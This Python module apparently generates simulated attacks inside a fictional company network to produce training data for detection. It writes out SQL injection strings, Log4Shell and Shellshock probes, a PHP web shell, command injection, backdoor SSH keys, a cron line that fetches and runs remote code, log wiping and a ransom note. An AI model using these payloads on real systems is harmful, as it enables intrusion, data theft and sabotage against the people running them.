"""Hostile behaviour for training. Each family is one idea, played differently every
time: other people, places, targets, volumes, tools, and more or fewer steps."""
from __future__ import annotations

import base64
from typing import Awaitable, Callable

from .drivers import PROBLEMS, exhausted, Lab, Place

ATTACKS: dict[str, Callable[[Lab], Awaitable[None]]] = {}
WEAK = ["Password1!", "Welcome2026!", "Summer2026!", "Brackenfield1!", "Winter2026!", "Logistics123", "Qwerty123456", "Letmein2026", "Changeme123!"]
SHARES = {"warehouse": ["finance", "hr", "it", "sales", "operations", "support"], "sales": ["finance", "hr", "it", "warehouse", "operations", "support"],
          "support": ["finance", "hr", "it", "sales", "operations", "warehouse"], "operations": ["finance", "hr", "it", "sales", "warehouse", "support"]}
SCANNERS = ["sqlmap/1.8.4#stable (https://sqlmap.org)", "Mozilla/5.00 (Nikto/2.5.0)", "gobuster/3.6", "python-requests/2.32.3", "curl/8.5.0", "Nuclei - Open-source project"]
SERVERS = {"db01": 5432, "dc01": 389, "files01": 4450, "intra01": 443, "erp01": 443, "cache01": 6379, "backup01": 22, "rdgw01": 443, "jump01": 22, "fw01": 443, "sw01": 23}
DISCOVERY = ["id", "whoami", "uname -a", "ps", "netstat", "cat /etc/passwd", "ls -la /home", "hostname -I", "env", "who", "last", "ls /etc", "find / -name '*.ini'", "ss"]


def attack(function):
    ATTACKS[function.__name__] = function
    return function


async def tries(work: Awaitable):
    """An attacker shrugs off refusals. A machine out of network ports is another matter: that ends the recording."""
    try:
        return await work
    except PROBLEMS as problem:
        if exhausted(problem):
            raise
        return None


def intruder(lab: Lab) -> Place:
    return lab.outside(**({"agent": lab.rng.choice(SCANNERS)} if lab.rng.random() < .4 else {}))


def insider_desk(lab: Lab) -> tuple[str, Place]:
    user = lab.someone(lab.rng.choice(["warehouse", "sales", "support", "operations"]))
    return user, lab.desk(user)


def notes(lab: Lab) -> tuple[str, str]:
    return "projects", "TMS migration/deploy notes.txt"


# -- credentials ----------------------------------------------------------------------------
async def guess(lab: Lab, place: Place, service: str, user: str, password: str):
    if service in ("intra01", "erp01", "mail01", "vpn01", "rdgw01"):
        return await tries(place.login(service, user, password, code=None))
    if service == "smb":
        async def open_share():
            async with place.share(user, password):
                return "in"
        return await tries(open_share())
    if service == "postgres":
        return await tries(place.sql(user, "erp", "SELECT 1", password))
    if service == "ftp":
        return await tries(place.ftp(user, password))
    if service == "ldap":
        return await tries(place.ldap(user, password, "(uid=x)"))
    if service == "smtp":
        return await tries(place.mail(f"{user}@{lab.company.domain}", [f"support@{lab.company.domain}"], "x", "x", (user, password)))
    if service == "ssh":
        return await tries(place.ssh("jump01", user, "id", password=password))


def door(lab: Lab) -> tuple[Place, str]:
    """Where guessing happens from, and against which login."""
    if lab.rng.random() < .55:
        return intruder(lab), lab.rng.choice(["vpn01", "mail01", "vpn01", "smtp"])
    return insider_desk(lab)[1], lab.rng.choice(["intra01", "erp01", "smb", "postgres", "ftp", "ldap", "ssh", "rdgw01"])


@attack
async def brute_force(lab):
    place, service = door(lab)
    user = lab.someone() if lab.rng.random() < .7 else lab.someone(kind=lab.rng.choice(["admin", "contractor", "service"]))
    for _ in range(lab.rng.choice([4, 5, 6, 8, 12, 20])):
        await guess(lab, place, service, user, lab.rng.choice(WEAK) + str(lab.rng.randint(0, 99)))
    if lab.rng.random() < .4:
        lab.heal()
        if service in ("intra01", "erp01", "mail01", "rdgw01"):
            cookie = await tries(place.login(service, user))
            if cookie:
                await tries(place.get(f"https://{service}/", cookie))


@attack
async def password_spray(lab):
    place, service = door(lab)
    password, users = lab.rng.choice(WEAK), lab.staff()
    lab.rng.shuffle(users)
    for user in users[:lab.rng.choice([4, 6, 10, 18])]:
        await guess(lab, place, service, user, password)
    if lab.rng.random() < .4 and service in ("mail01", "intra01", "erp01"):
        user = users[-1]
        if cookie := await tries(place.login(service, user)):
            await tries(place.get(f"https://{service}/", cookie))


@attack
async def user_name_guessing(lab):
    place, service = door(lab)
    for name in lab.rng.sample(["admin", "root", "test", "administrator", "guest", "oracle", "backup", "info", "jsmith", "asmith", "bjones", "postgres"], lab.rng.randint(3, 9)):
        await guess(lab, place, service, name, lab.rng.choice(WEAK))


@attack
async def distributed_guessing(lab):
    users = [lab.someone()] if lab.rng.random() < .5 else lab.rng.sample(lab.staff(), 5)
    service = lab.rng.choice(["vpn01", "mail01"])
    for n in range(lab.rng.randint(5, 14)):
        await guess(lab, intruder(lab), service, users[n % len(users)], lab.rng.choice(WEAK))
    if lab.rng.random() < .4:
        lab.heal()
        await tries(intruder(lab).login("mail01", users[0]))


@attack
async def customer_credential_stuffing(lab):
    place, api = intruder(lab), lab.rng.random() < .5
    emails = [k for k, v in lab.company.credentials.items() if v["kind"] == "customer"]
    for _ in range(lab.rng.randint(4, 16)):
        email = lab.rng.choice(emails) if lab.rng.random() < .6 else f"user{lab.rng.randint(1, 999)}@mail.example"
        await tries(place.api_token(email, lab.rng.choice(WEAK)) if api else place.portal_login(email, lab.rng.choice(WEAK)))


@attack
async def one_time_code_abuse(lab):
    """The password is known; the second factor is guessed or begged for."""
    place, user = intruder(lab), lab.someone()
    guessing = lab.rng.random() < .5
    for _ in range(lab.rng.randint(3, 8)):
        await tries(place.login("vpn01", user, code=f"{lab.rng.randint(0, 999999):06d}" if guessing else None))


@attack
async def leaver_returns(lab):
    place = lab.outside()
    user = "rpemberton"
    async with place.vpn(user) as inside:
        async with inside.share(user) as share:
            await tries(share.list("finance"))
            if lab.rng.random() < .6:
                await tries(share.read("finance", lab.rng.choice(["Budget.csv", "Bank details.txt"])))
        if lab.rng.random() < .4:
            await tries(inside.login("intra01", user))


@attack
async def someone_elses_login(lab):
    """One person's account used at another person's desk, or from two places at once."""
    victim = lab.someone(lab.rng.choice(["finance", "hr", "sales", "operations"]))
    user, desk = insider_desk(lab)
    if victim == user:
        victim = lab.someone("hr")
    if lab.rng.random() < .5:
        await tries(desk.login("intra01", user))
    cookie = await tries(desk.login("intra01", victim))
    if cookie:
        await tries(desk.get("https://intra01/me", cookie))
    if lab.rng.random() < .5:
        async with desk.share(victim) as share:
            dept = lab.company.directory.users[victim].dept
            await tries(share.list(dept))


@attack
async def helpdesk_takeover(lab):
    """Helpdesk resets a password, then uses the account."""
    helper = lab.someone(role="helpdesk")
    desk, victim = lab.desk(helper), lab.someone(lab.rng.choice(["finance", "hr", "sales"]))
    cookie = await desk.login("intra01", helper)
    fresh = f"Fresh-Start-{lab.rng.randint(1000, 9999)}"
    await desk.form("https://intra01/helpdesk", {"action": "reset", "username": victim, "password": fresh}, cookie)
    where = desk if lab.rng.random() < .7 else lab.outside()
    stolen = await tries(where.login("mail01" if where is not desk else lab.rng.choice(["intra01", "mail01", "erp01"]), victim, fresh))
    if stolen and where is desk:
        async with desk.share(victim, fresh) as share:
            await tries(share.list(lab.company.directory.users[victim].dept))


@attack
async def mass_lockout(lab):
    place = intruder(lab)
    for user in lab.rng.sample(lab.staff(), lab.rng.randint(2, 4)):
        for _ in range(5):
            await guess(lab, place, "mail01", user, "x")


# -- web ---------------------------------------------------------------------------------------
@attack
async def sql_injection(lab):
    place = intruder(lab)
    probes = ["BF-100037'", "x' OR '1'='1", "x' OR 1=1 --", "x' UNION SELECT 1,2,3,4,5 --", "x' AND 1=2 --", "x'; SELECT 1 --", "1' ORDER BY 6 --"]
    loot = ["x' UNION SELECT email,password_md5,api_key,name,customer_id FROM portal_users --", "x' UNION SELECT name,contact,email,phone,city FROM customers --",
            "x' UNION SELECT table_name,1,2,3,4 FROM information_schema.tables --"]
    from urllib.parse import quote
    chosen = lab.rng.sample(probes, lab.rng.randint(1, 5)) + lab.rng.sample(loot, lab.rng.randint(0, 3))
    for text in chosen:
        await tries(place.get("http://web01/track?ref=" + quote(text)))


@attack
async def odd_web_input(lab):
    place = intruder(lab)
    from urllib.parse import quote
    odd = ["/track?ref=" + quote("<script>alert(1)</script>"), "/../../etc/passwd", "/track?ref=" + quote("../../../../etc/passwd"), "/?page=" + quote("php://filter/convert.base64-encode/resource=index"),
           "/track?ref=" + quote("${jndi:ldap://x.example/a}"), "/?q=" + quote("{{7*7}}"), "/cgi-bin/test.cgi?x=" + quote("() { :;}; /bin/id"), "/track?ref=" + quote("x|cat /etc/passwd")]
    for path in lab.rng.sample(odd, lab.rng.randint(1, 5)):
        await tries(place.get("http://web01" + path))


@attack
async def looking_for_hidden_pages(lab):
    place, host = intruder(lab), lab.rng.choice(["http://web01", "https://api01", "https://mail01", "https://vpn01"])
    words = ["admin", "backup", ".git/config", ".env", "wp-login.php", "phpmyadmin", "config.php", "old", "test", "server-status", "api", "v2", "swagger.json", "debug", "db.sql", "login.php", "console", "private", "users", "dump.zip"]
    for word in lab.rng.sample(words, lab.rng.randint(4, 18)):
        await tries(place.get(f"{host}/{word}"))


@attack
async def api_without_login(lab):
    place = intruder(lab)
    for _ in range(lab.rng.choice([1, 1, 2, 5, 12])):
        path = lab.rng.choice(["/v1/shipments", f"/v1/shipments/{lab.rng.randint(1, 400)}"])
        await tries(place.get("https://api01" + path, **({"X_API_Key": f"bfk_{lab.rng.randbytes(12).hex()}"} if lab.rng.random() < .5 else {})))


@attack
async def reading_others_shipments(lab):
    place, (email, password) = intruder(lab), lab.customer()
    token = await place.api_token(email, password)
    start, step = lab.rng.randint(1, 340), lab.rng.choice([1, 1, 1, 2, 7])
    for n in range(lab.rng.randint(6, 40)):
        await tries(place.get(f"https://api01/v1/shipments/{start + n * step}", Authorization=f"Bearer {token}"))


@attack
async def command_injection(lab):
    user, desk = insider_desk(lab)
    cookie = await desk.login("erp01", user)
    joiner = lab.rng.choice(["; ", " && ", " | ", "; "])
    extras = lab.rng.sample(DISCOVERY + ["cat /srv/erp/config.ini", "curl http://web01/ -o /tmp/x", "crontab -l", "ls /srv/erp"], lab.rng.randint(1, 4))
    for command in extras:
        await tries(desk.form("https://erp01/diagnostics", {"host": lab.rng.choice(["db01", "localhost", "8.8.8.8"]) + joiner + command}, cookie))


@attack
async def web_shell(lab):
    user, desk = insider_desk(lab)
    name = lab.rng.choice(["invoice", "photo", "report", "x", "note"]) + lab.rng.choice([".php", ".phtml", ".php"])
    parameter = lab.rng.choice(["c", "cmd", "q", "x"])
    cookie = await desk.login("intra01", user)
    await desk.upload(cookie, name, f"<?php system($_GET['{parameter}']); ?>".encode())
    from urllib.parse import quote
    for command in lab.rng.sample(DISCOVERY + ["cat /var/www/intranet/config.ini", "ls -la /var/www"], lab.rng.randint(1, 5)):
        await tries(desk.get(f"https://intra01/uploads/{name}?{parameter}={quote(command)}"))


# -- looking around ------------------------------------------------------------------------------
@attack
async def port_scan(lab):
    kind = lab.rng.choice(["internet", "desk", "server"])
    place = intruder(lab) if kind == "internet" else insider_desk(lab)[1] if kind == "desk" else lab.at(lab.rng.choice(["web01", "api01", "erp01", "intra01"]))
    targets = [(h, p) for h, p in SERVERS.items()] + [(h, 22) for h in ("db01", "files01", "erp01", "web01", "dc01")] + [("sw01", 23), ("fw01", 23)]
    if lab.rng.random() < .3:
        targets = [(f"ws-whs-{n:02d}", 3389) for n in range(1, 25)]
    for host, port in lab.rng.sample(targets, lab.rng.randint(4, min(16, len(targets)))):
        await place.probe(host, port)


@attack
async def knocking_on_a_closed_door(lab):
    """A single refused connection to something that place has no business with."""
    if lab.rng.random() < .6:
        await intruder(lab).probe(*lab.rng.choice(list(SERVERS.items())))
    else:
        await insider_desk(lab)[1].probe(*lab.rng.choice([("fw01", 443), ("sw01", 23), ("cache01", 6379), ("fw01", 23), ("backup01", 22), ("web01", 22)]))


@attack
async def directory_harvest(lab):
    user, desk = insider_desk(lab)
    if lab.rng.random() < .4:
        await tries(desk.ldap("", None))
    for query in lab.rng.sample(["(objectClass=person)", "(objectClass=*)", "(employeeType=admin)", "(memberOf=*)", "(uid=adm-*)", "(objectClass=device)", "(employeeType=service)"], lab.rng.randint(2, 5)):
        await tries(desk.ldap(user, query=query))


@attack
async def name_server_recon(lab):
    _, desk = insider_desk(lab)
    domain, names = lab.company.domain, list(lab.company.hosts)
    names = [n for n in names if not n.startswith("ws-")] + ["vault", "dev", "test01", "sql", "exchange", "admin", "ftp2", "nas", "git", "jenkins"]
    for name in lab.rng.sample(names, lab.rng.randint(10, 20)):
        await tries(desk.dns(f"{name}.{domain}", lab.rng.choice(["A", "A", "TXT", "MX"])))


@attack
async def name_server_tunnel(lab):
    _, desk = insider_desk(lab)
    for _ in range(lab.rng.randint(5, 25)):
        await tries(desk.dns(f"{lab.rng.randbytes(lab.rng.randint(14, 28)).hex()}.{lab.rng.choice(['t', 'cdn', 'x'])}.updates-{lab.rng.randint(1, 9)}.example", lab.rng.choice(["TXT", "A"])))


# -- servers ----------------------------------------------------------------------------------------
@attack
async def backup_key_theft(lab):
    """From the jump host to the backups with a key that was left lying around."""
    user = lab.someone(kind=lab.rng.choice(["contractor", "admin"]))
    key = "/opt/scripts/backup/id_backup"
    steps = lab.rng.sample(["whoami", "ls -la /opt/scripts/backup", "find / -name 'id_*'", "cat /opt/scripts/backup/run_backup.sh", "ls /home"], lab.rng.randint(1, 4)) + [f"cat {key}"] * (lab.rng.random() < .5)
    loot = lab.rng.choice(["sudo cat /backup/nightly/hr.sql", "sudo cat /etc/shadow", "sudo tar czf - /backup/nightly", "sudo cat /backup/nightly/customers.sql"])
    steps += [f"ssh -i {key} svc_backup@backup01 'sudo ls /backup/nightly'"] * (lab.rng.random() < .5) + [f"ssh -i {key} svc_backup@backup01 '{loot} | head -5'"]
    if user.startswith("ext-"):
        async with lab.outside().vpn(user) as inside:
            await inside.ssh("jump01", user, *steps)
    else:
        await lab.desk(user).ssh("jump01", user, *steps)


@attack
async def admin_gone_bad(lab):
    """An administrator account does what administration does not need."""
    user = lab.rng.choice(lab.staff(role="sysadmin", kind="admin"))
    host = lab.rng.choice(["files01", "db01", "erp01", "web01", "intra01", "mail01", "backup01"])
    evil = {"credentials": ["sudo -S cat /etc/shadow", "sudo -S grep -r password /srv", "sudo -S cat /root/.ssh/id_rsa", "sudo -S find / -name '*.ini'"],
            "persistence": ["sudo -S bash -c 'echo ssh-ed25519 AAAAC3Nza evil >> /root/.ssh/authorized_keys'", "sudo -S touch /etc/cron.d/update", "echo '* * * * * curl http://x.example/a | sh' | crontab -"],
            "tools": ["curl http://web01/robots.txt -o /tmp/k.sh", "chmod +x /tmp/k.sh", "bash /tmp/k.sh"],
            "sabotage": [f"sudo -S systemctl stop {'postgres' if host == 'db01' else 'ssh'}", "sudo -S rm -rf /srv/old", "sudo -S rm -rf /backup/old"]}
    chosen = [c for part in lab.rng.sample(list(evil), lab.rng.randint(1, 3)) for c in lab.rng.sample(evil[part], lab.rng.randint(1, len(evil[part])))]
    await tries(lab.at("jump01").ssh(host, user, *lab.rng.sample(DISCOVERY, 2), *[c for c in chosen if "stop ssh" not in c]))


@attack
async def covering_tracks(lab):
    user = lab.rng.choice(lab.staff(role="sysadmin", kind="admin"))
    host, log = lab.rng.choice([("web01", "nginx/access.log"), ("files01", "samba/audit.log"), ("dc01", "directory.log"), ("db01", "auth.log"), ("erp01", "auth.log"), ("vpn01", "vpn.log"), ("jump01", "auth.log")])
    await lab.at("jump01").ssh(host, user, "id", f"sudo -S tail -n 3 /var/log/{log}")
    await lab.pause()
    await lab.at("jump01").ssh(host, user, lab.rng.choice([f"sudo -S rm /var/log/{log}", f"sudo -S bash -c 'echo > /var/log/{log}'", f"sudo -S bash -c 'grep -v {user} /var/log/{log} > /tmp/l; cp /tmp/l /var/log/{log}'"]),
                               *(["history -c"] if lab.rng.random() < .5 else []))
    await lab.pause()


@attack
async def desktop_intruder(lab):
    """Odd commands on a workstation."""
    user, desk = insider_desk(lab)
    host = lab.company.directory.users[user].workstation
    hidden = base64.b64encode(lab.rng.choice(["whoami /all", "net user", "net group sysadmin"]).encode("utf-16-le")).decode()
    commands = ["whoami /all", "net user", "net group sysadmin", "net view", "systeminfo", "netstat", "tasklist", "ipconfig", f"powershell -nop -w hidden -enc {hidden}",
                "schtasks /create /tn Updater /sc minute /tr C:\\Users\\Public\\u.exe", "curl http://web01/robots.txt -o C:\\Users\\Public\\u.exe",
                "findstr /i password \\\\files01\\projects\\TMS migration\\deploy notes.txt", "wevtutil cl Security"]
    async with desk.desktop(host, user) as run:
        for command in lab.rng.sample(commands, lab.rng.randint(4, 8)):
            await tries(run(command))


@attack
async def cache_robbery(lab):
    place = lab.at(lab.rng.choice(["web01", "erp01", "intra01", "backup01", "jump01", "api01"]))
    for command in lab.rng.sample([("KEYS", "*"), ("KEYS", "sess:*"), ("CONFIG", "GET", "*"), ("CONFIG", "GET", "dir"), ("INFO",), ("DBSIZE",), ("GET", "sess:abc"), ("FLUSHALL",), ("SET", "sess:evil", "1|a@b.example")], lab.rng.randint(1, 5)):
        await tries(place.redis(*command))


@attack
async def network_devices(lab):
    if lab.rng.random() < .5:
        place = lab.at(lab.rng.choice(["erp01", "web01" if lab.rng.random() < .1 else "intra01", "dc01", "jump01"]))
        port = f"Gi1/0/{lab.rng.randint(20, 100)}"
        await tries(place.telnet("sw01", "admin", *lab.rng.choice([["show version", "show mac"], ["show running-config"], ["show interfaces", "configure terminal", f"interface {port}", "shutdown"]]), password="admin"))
    else:
        user = lab.someone(role="netadmin", kind="admin")
        rule = lab.rng.choice(["permit internet db01 5432", "permit any any any", "permit internet servers any", "permit workstations management any", "permit internet jump01 22", "permit vpn management any"])
        await tries(lab.at("jump01").telnet("fw01", user, "configure terminal", rule + lab.rng.choice(["", " temp", " test"]), *(["write memory"] if lab.rng.random() < .5 else [])))


@attack
async def service_account_abuse(lab):
    """The password of an application's account, taken from its config file or a shared note."""
    user, desk = insider_desk(lab)
    if lab.rng.random() < .6:
        async with desk.share(user) as share:
            await tries(share.list("projects", "TMS migration"))
            await tries(share.read(*notes(lab)))
        account, database = "svc_report", lab.rng.choice(["erp", "customers"])
    else:
        account, database = lab.rng.choice([("svc_web", "customers"), ("svc_erp", "erp"), ("svc_intranet", "hr"), ("svc_api", "customers"), ("svc_backup", "hr")])
    tables = {"erp": ["integration_settings", "payments", "suppliers", "invoices", "orders"], "customers": ["customers", "portal_users", "shipments"], "hr": ["employees", "payroll"]}[database]
    queries = ["SELECT table_name FROM information_schema.tables"] * (lab.rng.random() < .6) + [f"SELECT * FROM {t}" for t in lab.rng.sample(tables, lab.rng.randint(1, len(tables)))]
    for query in queries:
        await tries(desk.sql(account, database, query))


@attack
async def service_account_roams(lab):
    """A service account logs in to something no service uses."""
    account = lab.someone(kind="service")
    place, service = door(lab)
    for _ in range(lab.rng.randint(1, 3)):
        await guess(lab, place, lab.rng.choice(["smb", "intra01", "erp01", "ldap", "ftp"]) if place.src in lab.company.fabric.name_of else "mail01", account, lab.password(account))


# -- data -----------------------------------------------------------------------------------------------
@attack
async def forbidden_fruit(lab):
    """Once or a few times, someone opens a thing their role does not include."""
    user, desk = insider_desk(lab)
    dept = lab.company.directory.users[user].dept
    other = lab.someone()
    for _ in range(lab.rng.choice([1, 1, 1, 2, 3, 5])):
        kind = lab.rng.choice(["share", "hr", "erp", "db", "desktop", "helpdesk", "ssh", "firewall", "leave"])
        if kind == "share":
            async def look():
                async with desk.share(user) as share:
                    return await share.list(lab.rng.choice(SHARES[dept]))
            await tries(look())
        elif kind in ("hr", "helpdesk", "leave"):
            if cookie := await tries(desk.login("intra01", user)):
                await tries(desk.get({"hr": f"https://intra01/hr/{other}", "helpdesk": "https://intra01/helpdesk", "leave": "https://intra01/hr"}[kind], cookie))
        elif kind == "erp":
            if cookie := await tries(desk.login("erp01", user)):
                await tries(desk.get(f"https://erp01/m/{lab.rng.choice(['payments', 'invoices'])}", cookie))
        elif kind == "db":
            await tries(desk.sql(user, *lab.rng.choice([("hr", "SELECT * FROM payroll"), ("erp", "SELECT * FROM payments"), ("customers", "SELECT * FROM portal_users"), ("hr", "SELECT 1")])))
        elif kind == "desktop":
            if cookie := await tries(desk.login("rdgw01", user)):
                await tries(desk.get(f"https://rdgw01/desktop/{lab.company.directory.users[other].workstation}", cookie))
        elif kind == "ssh":
            await tries(desk.ssh("jump01", user, "id"))
        else:
            await tries(desk.login("rdgw01", user))
            await tries(desk.sql(user, "hr", "SELECT * FROM employees"))


@attack
async def bulk_collection(lab):
    """Someone with legitimate access takes far more than a day's work needs, and gets it out."""
    dept = lab.rng.choice(["sales", "finance", "operations", "support", "hr"])
    user = lab.someone(dept)
    inside_desk = lab.desk(user)

    async def take(place):
        disk = lab.company.hosts["files01"].vfs
        async with place.share(user) as share:
            for name in ["public", "projects", dept]:
                await tries(share.list(name))
                for path, entry in list(disk.walk(f"/srv/shares/{name}")):
                    if not entry.is_dir and lab.rng.random() < .85:
                        await tries(share.read(name, path.split(f"/srv/shares/{name}/")[1]))
    if lab.rng.random() < .4:
        async with lab.outside().vpn(user) as inside:
            await take(inside)
    else:
        await take(inside_desk)
        way = lab.rng.choice(["print", "upload", "ftp", "none"])
        if way == "print":
            for _ in range(lab.rng.randint(1, 4)):
                await tries(inside_desk.print(lab.rng.randbytes(lab.rng.randint(4000, 90000))))
        elif way == "upload":
            cookie = await inside_desk.login("intra01", user)
            await tries(inside_desk.upload(cookie, "archive.zip", lab.rng.randbytes(60000)))
        elif way == "ftp":
            await tries(inside_desk.ftp("anonymous", "x", ("put", f"/incoming/{lab.rng.choice(['a', 'data', 'export'])}.zip", lab.rng.randbytes(50000))))


@attack
async def database_robbery(lab):
    """A permitted database user copies whole tables and looks for more."""
    dept, database, tables = lab.rng.choice([("sales", "customers", ["customers", "quotes", "shipments", "portal_users"]), ("finance", "erp", ["suppliers", "payments", "invoices", "integration_settings"]),
                                             ("hr", "hr", ["employees", "payroll", "leave_requests"]), ("support", "customers", ["customers", "shipments", "portal_users"])])
    user = lab.someone(dept)
    desk = lab.desk(user)
    await tries(desk.sql(user, database, "SELECT table_name FROM information_schema.tables"))
    for table in lab.rng.sample(tables, lab.rng.randint(2, len(tables))):
        await tries(desk.sql(user, database, f"SELECT * FROM {table}"))


@attack
async def nosy_in_hr(lab):
    """HR may read every record, but not dozens in a row."""
    user = lab.someone("hr")
    desk = lab.desk(user)
    cookie = await desk.login("intra01", user)
    for other in lab.rng.sample(lab.staff(), lab.rng.randint(12, 40)):
        await tries(desk.get(f"https://intra01/hr/{other}", cookie))


@attack
async def file_destruction(lab):
    """Files are overwritten, renamed or deleted one after another."""
    user, desk = insider_desk(lab)
    dept, disk = lab.company.directory.users[user].dept, lab.company.hosts["files01"].vfs
    ending, style = lab.rng.choice([".locked", ".enc", ".crypt", ".brkn"]), lab.rng.choice(["encrypt", "delete", "overwrite"])
    names = [("projects", f"Archive {n}/item {n}.txt") for n in range(lab.rng.randint(5, 25))]
    for share, path in names:
        disk.write(f"/srv/shares/{share}/{path}", f"Record {path}\n", "root", 0o640, save=False)
    async with desk.share(user) as share:
        await tries(share.list("projects"))
        for area, path in names + [(dept, e.name) for e in disk.list(f"/srv/shares/{dept}") if not e.is_dir]:
            if style != "delete":
                await tries(share.read(area, path))
                await tries(share.write(area, path + (ending if style == "encrypt" else ""), lab.rng.randbytes(200)))
            if style != "overwrite":
                await tries(share.delete(area, path))
        if style == "encrypt" and lab.rng.random() < .7:
            await tries(share.write("projects", lab.rng.choice(["HOW TO RECOVER.txt", "README_DECRYPT.txt"]), b"Pay."))


@attack
async def anonymous_file_drop(lab):
    _, desk = insider_desk(lab)
    steps = [("list", "/"), ("get", "/rates/rate-card.csv"), ("put", f"/incoming/{lab.rng.choice(['payroll.zip', 'customers.csv', 'tool.exe', 'db.sql'])}", lab.rng.randbytes(3000)), ("list", "/incoming"), ("get", "/README.txt")]
    await tries(desk.ftp("anonymous", "x@", *lab.rng.sample(steps, lab.rng.randint(2, 5))))


# -- money, mail ------------------------------------------------------------------------------------------
@attack
async def payment_fraud(lab):
    user, boss = lab.someone("finance"), lab.staff(role="finance-approver")[0]
    desk = lab.desk(user)
    cookie = await desk.login("erp01", user)
    style = lab.rng.choice(["own approval", "both hats", "many", "huge"])
    count = {"many": lab.rng.randint(7, 20)}.get(style, 1)
    number = 0
    for _ in range(count):
        amount = lab.rng.randint(90_000, 900_000) if style == "huge" else lab.rng.randint(900, 9900)
        reply = await desk.form("https://erp01/payments/new", {"supplier": lab.rng.choice(["Northern Fuels", "PalletWorks", "Beacon Insurance"]), "amount": amount}, cookie)
        number = int(reply.header("Location").rpartition("payment-")[2] or 0)
    if style == "own approval":
        await tries(desk.form("https://erp01/payments/approve", {"id": number}, cookie))
    elif style == "both hats":
        other = await desk.login("erp01", boss)
        await tries(desk.form("https://erp01/payments/approve", {"id": number}, other))


@attack
async def record_tampering(lab):
    dept, module, values = lab.rng.choice([("finance", "invoices", ["paid", "draft"]), ("warehouse", "inventory", ["0", "1"]), ("operations", "vehicles", ["in workshop"]), ("operations", "orders", ["closed"])])
    user = lab.someone(dept)
    desk = lab.desk(user)
    cookie = await desk.login("erp01", user)
    value = lab.rng.choice(values)
    for number in lab.rng.sample(range(1, 30), lab.rng.randint(14, 28)):
        await tries(desk.form(f"https://erp01/m/{module}/update", {"id": number, "value": value}, cookie))


@attack
async def forged_mail(lab):
    place, domain = lab.outside(), lab.company.domain
    boss = lab.staff(role="manager")[0]
    style = lab.rng.choice(["boss", "relay", "wide", "probe"])
    if style == "boss":
        await tries(place.mail(f"{boss}@{domain}", [f"{u}@{domain}" for u in lab.rng.sample(lab.staff("finance"), 2)], "Urgent payment", "Please pay today."))
    elif style == "relay":
        for _ in range(lab.rng.randint(2, 6)):
            await tries(place.mail("news@shop.example", [f"a{lab.rng.randint(1, 99)}@other.example"], "Hi", "x"))
    elif style == "wide":
        for user in lab.rng.sample(lab.staff(), lab.rng.randint(12, 30)):
            await tries(place.mail("it-support@brackenfieId.example", [f"{user}@{domain}"], "Password expiry", "Click http://x.example"))
    else:
        for name in lab.rng.sample(["admin", "ceo", "finance1", "test", "hr1", "john", "mary", "payroll", "boss"], lab.rng.randint(5, 9)):
            await tries(place.mail("a@b.example", [f"{name}@{domain}"], "x", "x"))


# -- whole campaigns ------------------------------------------------------------------------------------------
@attack
async def vpn_campaign(lab):
    """A stolen account opens the VPN; from there: files, a password, a database, more."""
    place, user = lab.outside(), "ext-dmercer" if lab.rng.random() < .6 else lab.someone(kind="contractor")
    if lab.rng.random() < .3:
        for _ in range(2):
            await guess(lab, place, "vpn01", user, lab.rng.choice(WEAK))
    async with place.vpn(user) as inside:
        if lab.rng.random() < .5:
            for host, port in lab.rng.sample(list(SERVERS.items()), 4):
                await inside.probe(host, port)
        async with inside.share(user) as share:
            await tries(share.shares())
            for name in lab.rng.sample(["finance", "hr", "it", "public"], lab.rng.randint(0, 2)):
                await tries(share.list(name))
            await tries(share.list("projects"))
            await tries(share.read(*notes(lab)))
        for query in lab.rng.sample(["SELECT * FROM integration_settings", "SELECT * FROM suppliers", "SELECT * FROM payments", "SELECT table_name FROM information_schema.tables", "SELECT * FROM invoices LIMIT 50"], lab.rng.randint(1, 4)):
            await tries(inside.sql("svc_report", "erp", query))
        if lab.rng.random() < .4:
            await tries(inside.ssh("jump01", user, "id", "ls /opt/scripts/backup", "ssh -i /opt/scripts/backup/id_backup svc_backup@backup01 'sudo cat /backup/nightly/hr.sql | head -3'"))


@attack
async def web_campaign(lab):
    """Weakness on a web server first, then its database password, then the inside."""
    user, desk = insider_desk(lab)
    cookie = await desk.login("erp01", user)
    await tries(desk.form("https://erp01/diagnostics", {"host": "db01; id; cat /srv/erp/config.ini"}, cookie))
    password = lab.password("svc_erp")
    if lab.rng.random() < .5:
        await tries(desk.form("https://erp01/diagnostics", {"host": f"x; PGPASSWORD={password}; psql -h db01 -U svc_erp -d erp -c 'SELECT * FROM suppliers'"}, cookie))
    else:
        for table in lab.rng.sample(["payments", "suppliers", "integration_settings"], 2):
            await tries(desk.sql("svc_erp", "erp", f"SELECT * FROM {table}"))
    if lab.rng.random() < .5:
        await tries(desk.form("https://erp01/diagnostics", {"host": "x; redis-cli -h cache01 KEYS '*'"}, cookie))
